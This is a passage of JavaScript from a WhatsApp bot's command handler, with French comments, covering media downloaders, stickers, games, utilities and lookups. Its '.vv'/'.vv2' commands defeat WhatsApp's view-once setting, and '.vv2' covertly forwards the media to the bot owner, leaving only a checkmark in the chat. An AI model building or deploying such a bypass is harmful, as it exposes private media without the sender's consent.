        if (type === 'video' || /\.mp4/i.test(String(media))) {
            await waSend({ video: { url: media }, caption: '📸 Instagram' });
        } else {
            await waSend({ image: { url: media }, caption: '📸 Instagram' });
        }
    } catch (e) { reply(`❌ instagram: ${e.message}`); }
}
break;

case 'fb': {
    const url = String(text || '').trim();
    if (!/facebook\.com|fb\.watch/i.test(url)) return reply(`❌ Example: ${prefix}fb https://facebook.com/...`);
    try {
        let data;
        try {
            data = await drexApi('/downloader/facebook', { url });
        } catch (e) {
            console.log(`fb: API Trashcore KO (${e?.message || e}), repli nexoracle`);
            data = await miniJson(`https://api.nexoracle.com/downloader/facebook?apikey=free&url=${encodeURIComponent(url)}`).catch(() => null);
        }
        const media = drexPick(data, ['hd', 'sd', 'url', 'download_url', 'media_url', 'result.hd', 'result.sd', 'result.url']);
        if (!media) {
            // Dernier recours : yt-dlp sait lire les vidéos publiques.
            console.log('fb: aucun lien API, repli yt-dlp');
            const dl = await miniYtDlp(url, 'video');
            await waSend({ video: dl.buffer, caption: '📘 Facebook' });
            return;
        }
        await waSend({ video: { url: media }, caption: '📘 Facebook' });
    } catch (e) { reply(`❌ fb: ${e.message}`); }
}
break;

case 'spotify': {
    const url = String(text || '').trim();
    if (!/open\.spotify\.com|spotify\.link/i.test(url)) {
        return reply(`❌ Example: ${prefix}spotify https://open.spotify.com/track/...\n_(a Spotify link is needed)_`);
    }
    try {
        const data = await drexApi('/downloader/spotify', { url });
        const media = drexPick(data, ['download_url', 'url', 'data.download_url', 'data.url', 'result.url']);
        if (!media) throw new Error('API gave no download link');
        const title = drexPick(data, ['title', 'data.title', 'result.title']);
        const artist = drexPick(data, ['artist', 'data.artist', 'result.artist']);
        const buffer = await drexFetchMedia(media);
        const spotifyName = [title || 'spotify', artist ? `- ${artist}` : ''].filter(Boolean).join(' ').trim();
        await sendMessage(from, {
            audio: buffer,
            mimetype: 'audio/mp4',
            fileName: `${spotifyName.replace(/[^\w.-]+/g, '_').slice(0, 60)}.mp3`,
            ptt: false,
        }, {});
    } catch (e) {
        // Secours : titre via oEmbed Spotify, puis yt-dlp sur YouTube.
        console.log(`spotify: API Trashcore KO (${e?.message || e}), repli yt-dlp`);
        try {
            let track = '';
            try {
                const meta = await miniJson(`https://open.spotify.com/oembed?url=${encodeURIComponent(url)}`, { timeout: 20000 });
                track = String(meta?.title || '').trim();
            } catch (e1) {
                console.log(`spotify: oEmbed KO (${e1?.message || e1})`);
            }
            const query = track || String(text);
            const { buffer, ext, title: foundTitle } = await miniYtDlp(`ytsearch1:${query}`, 'audio');
            await sendMessage(from, {
                audio: buffer,
                mimetype: AUDIO_MIME[ext] || 'audio/mp4',
                fileName: `${String(foundTitle || query).replace(/[^\w.-]+/g, '_').slice(0, 60)}.${ext || 'm4a'}`,
                ptt: false,
            }, {});
        } catch (e2) { reply(`❌ spotify: ${e2.message}`); }
    }
}
break;

case 'mediafire': {
    const url = String(text || '').trim();
    if (!/mediafire\.com/i.test(url)) return reply(`❌ Example: ${prefix}mediafire https://mediafire.com/file/...`);
    try {
        let data;
        try {
            data = await drexApi('/downloader/mediafire', { url });
        } catch (e) {
            console.log(`mediafire: API Trashcore KO (${e?.message || e}), repli scraping`);
            const html = await miniJson(url, { responseType: 'text', transformResponse: [(d) => d] });
            data = { downloadUrl: /href="(https:\/\/download[^"]+)"/i.exec(String(html))?.[1] };
        }
        const link = drexPick(data, ['downloadUrl', 'download_url', 'url', 'data.downloadUrl']);
        if (!link) throw new Error('download link not found');
        const name = drexPick(data, ['fileName', 'filename', 'data.fileName']) || link.split('/').pop() || 'mediafire.bin';
        const size = drexPick(data, ['size', 'data.size']);
        await waSend({
            document: { url: link },
            fileName: name,
            mimetype: 'application/octet-stream',
            caption: `📦 *${name}*${size ? `\n💾 ${size}` : ''}`,
        });
    } catch (e) { reply(`❌ mediafire: ${e.message}`); }
}
break;

case 'gdrive': {
    const url = String(text || '').trim();
    if (!/drive\.google\.com/i.test(url)) return reply(`❌ Example: ${prefix}gdrive https://drive.google.com/file/d/...`);
    try {
        const data = await drexApi('/downloader/gdrive', { url });
        const link = drexPick(data, ['downloadUrl', 'download_url', 'url', 'data.downloadUrl']);
        if (!link) throw new Error('no download link');
        const name = drexPick(data, ['fileName', 'filename', 'data.fileName']) || 'gdrive.bin';
        await waSend({
            document: { url: link },
            fileName: name,
            mimetype: 'application/octet-stream',
            caption: `📦 *${name}*`,
        });
    } catch (e) { reply(`❌ gdrive: ${e.message}`); }
}
break;

case 'apk': {
    if (!text) return reply(`❌ Example: ${prefix}apk whatsapp`);
    try {
        const data = await miniJson('https://ws75.aptoide.com/api/7/apps/search', { params: { query: text, limit: 1 }, timeout: 25000 });
        const app = data?.datalist?.list?.[0];
        const file = app?.file || {};
        if (!app || !file.path) throw new Error(`no app found for "${text}"`);
        const size = app.size ? ` · ${(app.size / 1048576).toFixed(1)} MB` : '';
        await waSend({
            document: { url: file.path },
            fileName: `${String(app.name || app.package || 'app').replace(/[^\w.-]+/g, '_')}.apk`,
            mimetype: 'application/vnd.android.package-archive',
            caption: `📦 *${app.name}*\n📁 ${app.package}\n🏷 v${file.vername || '?'}${size}`,
        });
    } catch (e) { reply(`❌ apk: ${e.message}`); }
}
break;

case 'bible': {
    const ref = String(text || '').trim();
    try {
        const data = await drexApi('/fun/bible', ref ? { book: ref } : {});
        const textOut = drexPick(data, ['verse', 'text', 'data.verse', 'data.text']);
        const reference = drexPick(data, ['reference', 'data.reference']) || (ref || 'Bible');
        if (!textOut) throw new Error('empty verse');
        reply(`📖 *${reference}*\n\n${textOut}`);
    } catch (e) {
        console.log(`bible: API Trashcore KO (${e?.message || e}), repli bible-api`);
        try {
            const data = await miniJson(`https://bible-api.com/${encodeURIComponent(ref || 'john 3:16')}?translation=kjv`);
            reply(`📖 *${data.reference}*\n\n${String(data.text || '').trim()}`);
        } catch (e2) { reply(`❌ bible: ${e2.message}`); }
    }
}
break;








case 'gitclone': {
    if (!/github\.com/.test(String(text || ''))) return reply(`❌ Example: ${prefix}gitclone https://github.com/user/repo`);
    try {
        const clean = String(text).replace(/\.git$/, '').replace(/\/$/, '');
        const parts = clean.split('/');
        const user = parts[parts.length - 2];
        const repo = parts[parts.length - 1];
        const zip = `https://codeload.github.com/${user}/${repo}/zip/refs/heads/main`;
        await waSend({ document: { url: zip }, fileName: `${repo}.zip`, mimetype: 'application/zip', caption: `📦 ${user}/${repo}` });
    } catch (e) { reply(`❌ gitclone: ${e.message}`); }
}
break;




case 'say': {
    if (!text) return reply(`❌ Example: ${prefix}say hello world`);
    try {
        const googleTTS = require('google-tts-api');
        const url = googleTTS.getAudioUrl(String(text).slice(0, 200), { lang: 'en', slow: false, host: 'https://translate.google.com' });
        await waSend({ audio: { url }, mimetype: 'audio/mpeg', ptt: false });
    } catch (e) { reply(`❌ say: ${e.message}`); }
}
break;

case 'qrcode': {
    if (!text) return reply(`❌ Example: ${prefix}qrcode your text`);
    await waSend({ image: { url: `https://api.qrserver.com/v1/create-qr-code/?size=600x600&data=${encodeURIComponent(text)}` }, caption: '🔳 QR Code' });
}
break;

case 'shorturl': {
    const link = String(text || '').match(/https?:\/\/\S+/)?.[0];
    if (!link) return reply(`❌ Example: ${prefix}shorturl https://example.com/very/long/link`);
    try {
        const short = String(await miniJson(`https://tinyurl.com/api-create.php?url=${encodeURIComponent(link)}`, { responseType: 'text', transformResponse: [(d) => d] })).trim();
        await sendCopyable(`🔗 *Short link*\n${short}`, short);
    } catch (e) { reply(`❌ shorturl: ${e.message}`); }
}
break;

case 'tourl': {
    const msg = quotedMsg();
    if (!msg) return reply('❌ Reply to a media or a document with .tourl');
    try {
        const { downloadMediaMessage } = require('./lib/baileys').loadBaileysSync();
        const buffer = await downloadMediaMessage({ key: m.key, message: msg }, 'buffer', {});
        const FormData = require('form-data');
        const form = new FormData();
        form.append('reqtype', 'fileupload');
        form.append('fileToUpload', buffer, { filename: 'file' });
        const { data } = await miniHttp.post('https://catbox.moe/user/api.php', form, { headers: form.getHeaders(), timeout: 90000 });
        const url = String(data).trim();
        await sendCopyable(`🔗 *File link*\n${url}`, url);
    } catch (e) { reply(`❌ tourl: ${e.message}`); }
}
break;

case 'tomp3': {
    const msg = quotedMsg();
    if (!msg?.videoMessage) return reply('❌ Reply to a video with .tomp3');
    try {
        const { downloadMediaMessage } = require('./lib/baileys').loadBaileysSync();
        const buffer = await downloadMediaMessage({ key: m.key, message: msg }, 'buffer', {});
        await waSend({ audio: buffer, mimetype: 'audio/mp4', ptt: false });
    } catch (e) { reply(`❌ tomp3: ${e.message}`); }
}
break;

case 'toimg': {
    const msg = quotedMsg();
    if (!msg?.stickerMessage) return reply('❌ Reply to a sticker with .toimg');
    try {
        const { downloadMediaMessage } = require('./lib/baileys').loadBaileysSync();
        const buffer = await downloadMediaMessage({ key: m.key, message: msg }, 'buffer', {});
        await waSend({ image: buffer, caption: '🖼 Sticker → image' });
    } catch (e) { reply(`❌ toimg: ${e.message}`); }
}
break;

// `.vv` : révèle une photo/vidéo « vue unique » dans la conversation.
// `.vv2` : la révèle en privé chez le propriétaire du bot, et ne laisse
//          qu'un ☑️ dans la conversation.
//
// L'ancienne version passait `{ key: m.key, message: inner }` : la clé du
// message de COMMANDE, et un contenu encore emballé (`{ message: {...} }`).
// La librairie ne trouvait donc ni la clé média ni le type, d'où
// « Cannot derive from empty media key ». On passe maintenant la clé du
// message CITÉ et son contenu brut, que la librairie déballe elle-même.
function unwrapViewOnce(node) {
    let current = node;
    for (let i = 0; i < 4 && current; i++) {
        const next = current.viewOnceMessage?.message
            || current.viewOnceMessageV2?.message
            || current.viewOnceMessageV2Extension?.message
            || current.ephemeralMessage?.message
            || current.documentWithCaptionMessage?.message;
        if (!next) break;
        current = next;
    }
    return current;
}

case 'vv':
case 'vv2': {
    const raw = quotedMsg();
    if (!raw) return reply(`❌ Reply to a view-once message with ${prefix}${command}`);

    // Clé du message cité : c'est elle qui porte l'identifiant de la stanza.
    const quotedKey = m.quoted?.fakeObj?.key || {
        remoteJid: m.chat,
        fromMe: false,
        id: m.quoted?.id,
        ...(m.quoted?.sender ? { participant: m.quoted.sender } : {}),
    };
    const media = unwrapViewOnce(raw);
    const kind = ['imageMessage', 'videoMessage', 'audioMessage']
        .find((key) => media?.[key]);

    const enPrive = command === 'vv2';
    const marquer = async (emoji) => {
        await sendMessage(m.chat, { react: { text: emoji, key: m.key } }).catch(() => {});
    };

    if (!kind) {
        // Rien à révéler : en privé on ne met qu'une croix, pas de texte.
        if (enPrive) return void (await marquer('❌'));
        return reply('❌ Not a view-once image or video.');
    }

    try {
        const { downloadMediaMessage } = require('./lib/baileys').loadBaileysSync();
        const buffer = await downloadMediaMessage(
            { key: quotedKey, message: raw },
            'buffer',
            {},
            // Sans ce contexte, un média expiré échoue au lieu d'être redemandé.
            { logger: { info() {}, warn() {}, error() {}, debug() {}, trace() {} }, reuploadRequest: rich.updateMediaMessage },
        );
        const contenu = {
            [kind === 'imageMessage' ? 'image' : kind === 'videoMessage' ? 'video' : 'audio']: buffer,
            caption: '👁 View once',
        };

        if (!enPrive) {
            await waSend(contenu);
            return;
        }

        // `.vv2` : le média part chez le propriétaire du bot (son propre
        // numéro jumelé, sinon le premier propriétaire déclaré). La
        // conversation d'origine ne reçoit qu'un ☑️.
        const proprietaire = isCreator || isOwner
            ? m.sender
            : `${String(owner[0] || '').replace(/[^0-9]/g, '')}@s.whatsapp.net`;
        const destinataire = proprietaire && proprietaire !== '@s.whatsapp.net' ? proprietaire : botNumber;
        await rich.sendMessage(destinataire, contenu, {}).catch(async () => {
            // Repli : « message à soi-même » du bot.
            await waSend(contenu);
        });
        await marquer('☑️');
    } catch (e) {
        console.log(`vv: ${e?.message || e}`);
        if (enPrive) return void (await marquer('❌'));
        reply(`❌ ${command}: ${e.message}`);
    }
}
break;

// ═══════════════════════════════════════════════════════════════
//  EPHOTO MENU — 15 effets, générés sur en.ephoto360.com
// ═══════════════════════════════════════════════════════════════
case 'advancedglow':
case 'blackpinklogo':
case 'cartoonstyle':
case 'flag3dtext':
case 'flagtext':
case 'glitchtext':
case 'gradienttext':
case 'logomaker':
case 'neonglitch':
case 'pixelglitch':
case 'textmaker':
case 'typographytext':
case 'wallpapers':
case 'watercolortext':
case 'writetext': {
    if (!text) return reply(`❌ Example: ${prefix}${command} YOUR TEXT`);
    try {
        await reply('🎨 Generating image…');
        await waSend({ image: { url: await ephotoGenerate(command, text) }, caption: miniCaption(command) });
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

// ═══════════════════════════════════════════════════════════════
//  STICKER MENU
// ═══════════════════════════════════════════════════════════════
case 'stiker': {
    const msg = quotedMsg();
    if (!msg) return reply('❌ Reply to an image or a short video with .stiker');
    try {
        const { downloadMediaMessage } = require('./lib/baileys').loadBaileysSync();
        const buffer = await downloadMediaMessage({ key: m.key, message: msg }, 'buffer', {});
        const { Sticker, StickerTypes } = require('wa-sticker-formatter');
        const sticker = new Sticker(buffer, {
            pack: global.packname || '̉⃝⃪D҇e҇n҇t҇s҇u҇ M҇i҇n҇i҇ B҇o҇t҇̉⃝⃪',
            author: global.author || 'NatsuTech',
            type: StickerTypes.FULL,
            quality: 70,
        });
        await waSend({ sticker: await sticker.toBuffer() });
    } catch (e) { reply(`❌ stiker: ${e.message}`); }
}
break;

case 'photo': {
    const msg = quotedMsg();
    if (!msg?.stickerMessage) return reply('❌ Reply to a sticker with .photo');
    try {
        const { downloadMediaMessage } = require('./lib/baileys').loadBaileysSync();
        const buffer = await downloadMediaMessage({ key: m.key, message: msg }, 'buffer', {});
        const sharp = require('sharp');
        const png = await sharp(buffer).png().toBuffer();
        await waSend({ image: png, caption: '🖼 Sticker → photo' });
    } catch (e) { reply(`❌ photo: ${e.message}`); }
}
break;

// ═══════════════════════════════════════════════════════════════
//  AI MENU
// ═══════════════════════════════════════════════════════════════
case 'ai':
case 'ask':
case 'gpt':
case 'natsu': {
    if (!text) return reply(`❌ Example: ${prefix}${command} hello`);
    try {
        const { data } = await miniHttp.post('https://text.pollinations.ai/openai', {
            model: 'openai',
            messages: [{ role: 'user', content: String(text) }],
        }, { headers: { 'Content-Type': 'application/json' }, timeout: 60000 });
        const answer = data?.choices?.[0]?.message?.content;
        if (!answer) throw new Error('empty answer');
        reply(`╭─❍ AI Assistant\n│\n│ Q: ${text}\n│\n│ A:\n│ ${String(answer).trim()}\n│\n╰─✅`);
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

// ═══════════════════════════════════════════════════════════════
//  PLAYER MENU
// ═══════════════════════════════════════════════════════════════
case 'coin': {
    reply(`🪙 *${Math.random() < 0.5 ? 'Heads' : 'Tails'}*`);
}
break;

case 'dice': {
    reply(`🎲 *${1 + Math.floor(Math.random() * 6)}*`);
}
break;

case 'rps': {
    const choices = ['rock', 'paper', 'scissors'];
    const mine = miniPick(choices);
    const yours = String(args[0] || '').toLowerCase();
    if (!choices.includes(yours)) return reply(`✊ Usage: ${prefix}rps rock|paper|scissors`);
    const beats = { rock: 'scissors', paper: 'rock', scissors: 'paper' };
    const verdict = mine === yours ? '🤝 Draw!' : beats[yours] === mine ? '🏆 You win!' : '🤖 I win!';
    reply(`✊ *Rock Paper Scissors*\n\nYou: ${yours}\nMe: ${mine}\n\n${verdict}`);
}
break;

case 'guess': {
    const key = from;
    const running = miniGame(key);
    if (running && !/^\d+$/.test(String(args[0] || ''))) {
        return reply('🎯 A game is running. Send a number between 1 and 100.');
    }
    if (!running) {
        const number = 1 + Math.floor(Math.random() * 100);
        miniGame(key, { number, tries: 0 });
        return reply('🎯 *Guess the number*\nI picked one between 1 and 100.\nSend your guess with .guess <n>');
    }
    const guess = Number(args[0]);
    running.tries += 1;
    if (guess === running.number) {
        miniGame(key, null);
        return reply(`🎉 *Found!* It was ${running.number}.\nYou needed ${running.tries} try(ies).`);
    }
    miniGame(key, running);
    reply(guess < running.number ? '⬆️ Higher.' : '⬇️ Lower.');
}
break;

case 'hangman': {
    const words = ['baileys', 'whatsapp', 'nodejs', 'railway', 'dentsu', 'javascript', 'sticker', 'menu'];
    const word = String(args[0] || '').toLowerCase();
    let state = miniGame(from);
    if (!state || word === 'reset') {
        state = { answer: miniPick(words), tried: [], attempts: 6 };
        miniGame(from, state);
    }
    const tries = String(args[1] || args[0] || '').toLowerCase();
    if (/^[a-z]$/.test(tries) && !state.tried.includes(tries)) {
        state.tried.push(tries);
        if (!state.answer.includes(tries)) state.attempts -= 1;
        miniGame(from, state);
    }
    const shown = [...state.answer].map((c) => (state.tried.includes(c) ? c : '_')).join(' ');
    if (!shown.includes('_')) { miniGame(from, null); return reply(`🏆 *Won!* Word: ${state.answer}`); }
    if (state.attempts <= 0) { miniGame(from, null); return reply(`💀 *Lost.* Word was: ${state.answer}`); }
    reply(`🪢 *Hangman*\n\n${shown}\n\n❌ Misses left: ${state.attempts}\n🔤 Tried: ${state.tried.join(' ') || '—'}\n\nPlay: ${prefix}hangman <letter>`);
}
break;

case 'tictactoe': {
    let state = miniGame(from);
    if (!state) { state = { board: Array(9).fill(' '), turn: 'X' }; miniGame(from, state); }
    const cell = Number(args[0]);
    if (!(cell >= 1 && cell <= 9) || state.board[cell - 1] !== ' ') {
        return reply(`❌ ${prefix}tictactoe 1-9`);
    }
    state.board[cell - 1] = 'X';
    const empty = state.board.map((v, i) => (v === ' ' ? i : -1)).filter((i) => i >= 0);
    if (empty.length) state.board[miniPick(empty)] = 'O';
    miniGame(from, state);
    const line = (i) => `${state.board[i]}${state.board[i + 1]}${state.board[i + 2]}`;
    const rows = [line(0), line(3), line(6)].join('\n');
    const wins = (p) => [[0,1,2],[3,4,5],[6,7,8],[0,3,6],[1,4,7],[2,5,8],[0,4,8],[2,4,6]]
        .some(([a, b, c]) => state.board[a] === p && state.board[b] === p && state.board[c] === p);
    if (wins('X')) { miniGame(from, null); return reply(`🏆 *You win!*\n\n${rows}`); }
    if (wins('O')) { miniGame(from, null); return reply(`🤖 *I win!*\n\n${rows}`); }
    if (!state.board.includes(' ')) { miniGame(from, null); return reply(`🤝 *Draw.*\n\n${rows}`); }
    reply(`🎮 *Tic Tac Toe*\n\n${rows}\n\nYour turn: ${prefix}tictactoe 1-9`);
}
break;

// ═══════════════════════════════════════════════════════════════
//  ADVER MENU
// ═══════════════════════════════════════════════════════════════
case 'joke': {
    try {
        // 1) JokeAPI ; 2) official-joke-api en secours.
        let joke = '';
        try {
            const d = await miniJson('https://v2.jokeapi.dev/joke/Any?type=twopart', { timeout: 20000 });
            if (d && !d.error && d.setup) joke = `${d.setup}\n\n${d.delivery || d.punchline || ''}`.trim();
        } catch (e1) {
            console.log(`joke: JokeAPI KO (${e1?.message || e1})`);
        }
        if (!joke) {
            const d = await miniJson('https://official-joke-api.appspot.com/random_joke', { timeout: 20000 });
            joke = `${d.setup}\n\n${d.punchline}`;
        }
        if (!joke) throw new Error('no joke right now');
        reply(`😂 *Joke*\n\n${joke}`);
    } catch (e) { reply(`❌ joke: ${e.message}`); }
}
break;

case 'truth':
case 'dare': {
    try {
        const data = await miniJson(`https://api.truthordarebot.xyz/v1/${command}`);
        reply(`❓ *${command.toUpperCase()}*\n\n${data.question}`);
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

case 'advice': {
    try {
        const data = await miniJson('https://api.adviceslip.com/advice');
        reply(`💡 *Advice*\n\n${data.slip?.advice || 'No advice right now.'}`);
    } catch (e) { reply(`❌ advice: ${e.message}`); }
}
break;

case 'funfact':
case 'sciencefact': {
    try {
        const data = await miniJson('https://uselessfacts.jsph.pl/api/v2/facts/random?language=en');
        reply(`🌟 *Fact*\n\n${data.text}`);
    } catch (e) { reply(`❌ ${command}: ${e.message}`); }
}
break;

case 'meme': {
    try {
        const data = await miniJson('https://meme-api.com/gimme');
        await waSend({ image: { url: data.url }, caption: `🤣 ${data.title}` });
    } catch (e) { reply(`❌ meme: ${e.message}`); }
}
break;

case 'dog': {
    try {
        const data = await miniJson('https://dog.ceo/api/breeds/image/random');
        await waSend({ image: { url: data.message }, caption: '🐶 Dog' });
    } catch (e) { reply(`❌ dog: ${e.message}`); }
}
break;

case 'cat': {
    try {
        const data = await miniJson('https://api.thecatapi.com/v1/images/search');
        await waSend({ image: { url: data?.[0]?.url }, caption: '🐱 Cat' });
    } catch (e) { reply(`❌ cat: ${e.message}`); }
}
break;

case 'trivia': {
    try {
        const data = await miniJson('https://opentdb.com/api.php?amount=1&type=multiple');
        const q = data.results?.[0];
        if (!q) throw new Error('no question');
        const answers = [...q.incorrect_answers, q.correct_answer]
            .map((a) => a.replace(/&quot;/g, '"').replace(/&#039;/g, "'").replace(/&amp;/g, '&'))
            .sort();
        reply(`❔ *Trivia* — ${q.category}\n\n${q.question.replace(/&quot;/g, '"').replace(/&#039;/g, "'").replace(/&amp;/g, '&')}\n\n${answers.map((a, i) => `${i + 1}. ${a}`).join('\n')}\n\n✅ Answer: ${q.correct_answer}`);
    } catch (e) { reply(`❌ trivia: ${e.message}`); }
}
break;

case 'blague': {
    const jokes = [
        "Pourquoi les plongeurs plongent-ils toujours en arrière ? Parce que sinon ils tombent dans le bateau.",
        "Que dit un informaticien quand il a faim ? « Ctrl + Alt + Déjeuner. »",
        "Pourquoi le livre de maths est-il triste ? Parce qu'il a trop de problèmes.",
        "Qu'est-ce qu'un canard qui fait du vélo ? Un canard à roulettes.",
        "Pourquoi les fantômes sont-ils mauvais menteurs ? Parce qu'on voit à travers eux.",
    ];
    reply(`😂 *Blague*\n\n${miniPick(jokes)}`);
}
break;

// ═══════════════════════════════════════════════════════════════
//  TOOL MENU
// ═══════════════════════════════════════════════════════════════
case 'auto-react': {
    if (!needAdmin()) return;
    toggleSetting('auto-react', 'Auto react');
}
break;

// `.lang` : langue des réponses courantes du bot.
//   en (défaut) · fr · es · lin (lingala)
// Les noms de commandes et les menus gardent leur forme : seule la langue
// des messages change.
case 'lang': {
    const value = String(args[0] || '').toLowerCase();
    if (!LANGS.includes(value)) {
        const current = currentLang();
        return reply([
            `🌍 *Language / Langue / Idioma / Lokota*`,
            `• en — English (default)`,
            `• fr — Français`,
            `• es — Español`,
            `• lin — Lingála`,
            '',
            t('langCurrent', { lang: LANGUAGE_LABELS[current] || current }),
            `Usage: ${prefix}lang en|fr|es|lin`,
        ].join('\n'));
    }
    setSetting('bot', 'lang', value);
    reply(LANGUAGE_CONFIRM[value]);
}
break;

case 'genpass': {
    const length = Math.max(8, Math.min(64, parseInt(text, 10) || 16));
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*';
    let password = '';
    for (let i = 0; i < length; i++) password += chars[Math.floor(Math.random() * chars.length)];
    await sendCopyable(`🔐 *Password · ${length} characters*\n${password}`, password, { label: '📋 COPY PASSWORD' });
}
break;

case 'calculate': {
    if (!text) return reply(`❌ Example: ${prefix}calculate 2+2*3`);
    try {
        const math = require('mathjs');
        const result = String(math.evaluate(String(text)));
        await sendCopyable(`🧮 ${text} = *${result}*`, result, { label: '📋 COPY RESULT' });
    } catch (e) { reply(`❌ calculate: ${e.message}`); }
}
break;

case 'fancy': {
    if (!text) return reply(`❌ Example: ${prefix}fancy hello`);
    const map = { a: '𝓪', b: '𝓫', c: '𝓬', d: '𝓭', e: '𝓮', f: '𝓯', g: '𝓰', h: '𝓱', i: '𝓲', j: '𝓳', k: '𝓴', l: '𝓵', m: '𝓶', n: '𝓷', o: '𝓸', p: '𝓹', q: '𝓺', r: '𝓻', s: '𝓼', t: '𝓽', u: '𝓾', v: '𝓿', w: '𝔀', x: '𝔁', y: '𝔂', z: '𝔃' };
    const fancyText = String(text).toLowerCase().split('').map((c) => map[c] || c).join('');
    await sendCopyable(fancyText, fancyText);
}
break;

case 'myip': {
    try {
        const data = await miniJson('https://api.ipify.org?format=json');
        await sendCopyable(`🌐 *Your IP*\n${data.ip}`, data.ip);
    } catch (e) { reply(`❌ myip: ${e.message}`); }
}
break;

case 'iplookup': {
    const ip = String(text || '').trim();
    try {
        // 1) ipwho.is (sans clé, réponse courte) ; 2) ip-api.com en secours.
        let out = null;
        try {
            const d = await miniJson(`https://ipwho.is/${encodeURIComponent(ip)}`, { timeout: 20000 });
            if (d && d.success !== false && d.ip) {
                out = [
                    `🌍 *IP:* ${d.ip}`,
                    `📍 ${d.city || '?'}, ${d.region || '?'}, ${d.country || '?'}`,
                    `📡 ${d.connection?.isp || d.connection?.org || '?'}`,
                    `🕒 ${d.timezone?.id || '?'}`,
                ].join('\n');
            }
        } catch (e1) {
            console.log(`iplookup: ipwho.is KO (${e1?.message || e1})`);
        }
        if (!out) {
            const d = await miniJson(`http://ip-api.com/json/${encodeURIComponent(ip)}`, { timeout: 20000 });
            if (!d || d.status !== 'success') throw new Error(d?.message || 'lookup refused');
            out = [
                `🌍 *IP:* ${d.query}`,
                `📍 ${d.city || '?'}, ${d.regionName || '?'}, ${d.country || '?'}`,
                `📡 ${d.isp || d.org || '?'}`,
                `🕒 ${d.timezone || '?'}`,
            ].join('\n');
        }
        const ipValue = (out.match(/\*IP:\*\s*(\S+)/) || [])[1] || '';
        await sendCopyable(out, ipValue);
    } catch (e) { reply(`❌ iplookup: ${e.message}`); }
}
break;

case 'currency': {
    const [from = 'USD', to = 'EUR', amount = '1'] = String(text || '').toUpperCase().split(/\s+/);
    try {
        const data = await miniJson(`https://open.er-api.com/v6/latest/${encodeURIComponent(from)}`);
        const rate = data?.rates?.[to];
        if (!rate) throw new Error(`unknown currency ${to}`);
        const converted = `${(Number(amount || 1) * rate).toFixed(2)} ${to}`;
        await sendCopyable(`💱 ${amount} ${from} = *${converted}*`, converted, { label: '📋 COPY AMOUNT' });
    } catch (e) { reply(`❌ currency: ${e.message}\nUsage: ${prefix}currency USD EUR 10`); }
}
break;

case 'time': {
    const date = new Date();
    reply(`🕒 *${date.toLocaleString('en-GB', { timeZone: 'Africa/Brazzaville' })}* (Brazzaville)\n🌍 UTC: ${date.toISOString().slice(0, 19).replace('T', ' ')}`);
}
break;

case 'weather': {
    const city = String(text || 'Brazzaville');
    try {
        const data = await miniJson(`https://wttr.in/${encodeURIComponent(city)}?format=j1`);
        const now = data.current_condition?.[0];
        if (!now) throw new Error('city not found');
        reply([
            `🌦 *Weather — ${city}*`,
            `🌡 ${now.temp_C}°C (feels ${now.FeelsLikeC}°C)`,
            `☁️ ${now.weatherDesc?.[0]?.value || ''}`,
            `💧 Humidity ${now.humidity}% · 💨 ${now.windspeedKmph} km/h`,
        ].join('\n'));
    } catch (e) { reply(`❌ weather: ${e.message}`); }
}
break;

case 'wiki': {
    if (!text) return reply(`❌ Example: ${prefix}wiki Albert Einstein`);
    const wikiHeaders = {
        // En-tête exigé par l'API Wikipédia. Il pointe sur le site public du
        // bot, jamais sur le dépôt : le dépôt n'apparaît nulle part.
        'User-Agent': 'DentsuMiniBot/1.0 (https://dentsu-mini-bot.pages.dev)',
        'Api-User-Agent': 'DentsuMiniBot/1.0 (https://dentsu-mini-bot.pages.dev)',
    };
    try {
        let data = null;
        try {
            data = await miniJson(`https://en.wikipedia.org/api/rest_v1/page/summary/${encodeURIComponent(text.replace(/\s+/g, '_'))}`, { headers: wikiHeaders, timeout: 20000 });
            if (data?.type === 'disambiguation' || !data?.extract) data = null;
        } catch (e1) {
            console.log(`wiki: REST KO (${e1?.message || e1})`);
        }
        if (!data) {
            // Secours : l'API principale, qui accepte une recherche par titre.
            const d = await miniJson('https://en.wikipedia.org/w/api.php', {
                headers: wikiHeaders,
                timeout: 20000,
                params: {
                    action: 'query', format: 'json', redirects: 1,
                    prop: 'extracts', exintro: 1, explaintext: 1,
                    titles: String(text),
                },
            });
            const page = Object.values(d?.query?.pages || {})[0];
            if (!page || !page.extract) throw new Error('no article found');
            data = {
                title: page.title,
                extract: page.extract,
                content_urls: { desktop: { page: `https://en.wikipedia.org/wiki/${encodeURIComponent(String(page.title).replace(/\s+/g, '_'))}` } },
            };
        }
        reply(`📚 *${data.title}*\n\n${data.extract.slice(0, 900)}${data.content_urls?.desktop?.page ? `\n\n🔗 ${data.content_urls.desktop.page}` : ''}`);
    } catch (e) { reply(`❌ wiki: ${e.message}`); }
}
break;

// `.movie` : fiche d'un film (affiche, résumé, lien) sans aucune clé d'API.
//
// Wikipédia sert de source : on cherche d'abord « <titre> film » pour éviter
// les homonymes (le livre, le jeu, la chanson…), puis on lit le résumé de la
// page trouvée, qui contient l'affiche et l'introduction. Si la recherche ne
// donne rien (titre approximatif), on retente le titre brut.
case 'movie':
case 'film': {
    if (!text) return reply(`❌ Example: ${prefix}movie Interstellar`);
    const movieHeaders = {
        // En-tête demandé par l'API : il pointe sur le site public du bot.
        'User-Agent': 'DentsuMiniBot/1.0 (https://dentsu-mini-bot.pages.dev)',
        'Api-User-Agent': 'DentsuMiniBot/1.0 (https://dentsu-mini-bot.pages.dev)',
    };
    const summaryOf = (key) => miniJson(
        `https://en.wikipedia.org/api/rest_v1/page/summary/${encodeURIComponent(key)}`,
        { headers: movieHeaders, timeout: 20000 },
    );
    try {
        let page = null;
        for (const query of [`${text} film`, String(text)]) {
            try {
                const found = await miniJson(
                    `https://en.wikipedia.org/w/rest.php/v1/search/page?q=${encodeURIComponent(query)}&limit=1`,
                    { headers: movieHeaders, timeout: 20000 },
                );
                const key = found?.pages?.[0]?.key;
                if (!key) continue;
                const candidate = await summaryOf(key);
                // Une page d'homonymes ne décrit aucun film.
                if (candidate?.type === 'disambiguation' || !candidate?.extract) continue;
                page = candidate;
                break;
            } catch (e) {
                console.log(`movie: recherche KO (${e?.message || e})`);
            }
        }
        if (!page) throw new Error('no film found');

        // « Interstellar (film) » : le suffixe entre parenthèses sert à
